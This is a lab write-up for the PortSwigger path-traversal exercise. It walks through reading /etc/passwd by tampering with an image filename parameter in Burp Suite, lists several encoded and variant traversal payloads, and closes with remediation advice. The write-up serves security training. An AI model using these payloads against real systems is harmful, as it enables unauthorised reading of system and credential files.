# Lab 01 : File path traversal, simple case

**Difficulty:** Apprentice  
**Status:** Solved  
**Category:** Path Traversal

### Objective
Exploit a file path traversal vulnerability in product image retrieval to read the contents of `/etc/passwd`.

### Vulnerability
The application uses a `filename` parameter to retrieve product images without properly restricting directory traversal.

### Exploitation

1. Open the lab and browse the product page.
2. Intercept the product image request using Burp Suite.
3. Send the request to Repeater.
4. Locate the `filename` parameter.
5. Replace its value with:

**Payload:**
```text
../../../etc/passwd
```
6. Send the request.
7. Observe the response containing the contents of `/etc/passwd`.

### Alternative Payloads

**1. Different traversal depths**
```text
../../../../etc/passwd
../../../../../etc/passwd
../../../../../../etc/passwd
```

**2. Absolute path**
```text
/etc/passwd
```

**3. URL-encoded payloads**
```text
..%2f..%2f..%2fetc%2fpasswd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
```

**4. Double URL encoding**
```text
..%252f..%252f..%252fetc%252fpasswd
```

**5. Mixed slash variations**
```text
..\/..\/..\/etc/passwd
....//....//....//etc/passwd
```

**6. Null byte variation**
```text
../../../etc/passwd%00
```

*Note: Alternative payloads are testing variations, not necessarily confirmed working against this lab. Their effectiveness depends on application filtering and URL decoding behavior.*

### Key Finding
The application failed to properly validate user-controlled file paths, allowing access to files outside the intended image directory.

### Remediation
- Canonicalize and validate file paths.
- Restrict file access to an authorized directory.
- Use an allowlist of permitted filenames.
- Avoid directly using user-controlled paths.

### References
- [PortSwigger - Path Traversal](https://portswigger.net/web-security/file-path-traversal)
- [PortSwigger - Lab: File path traversal, simple case](https://portswigger.net/web-security/file-path-traversal/lab-simple)
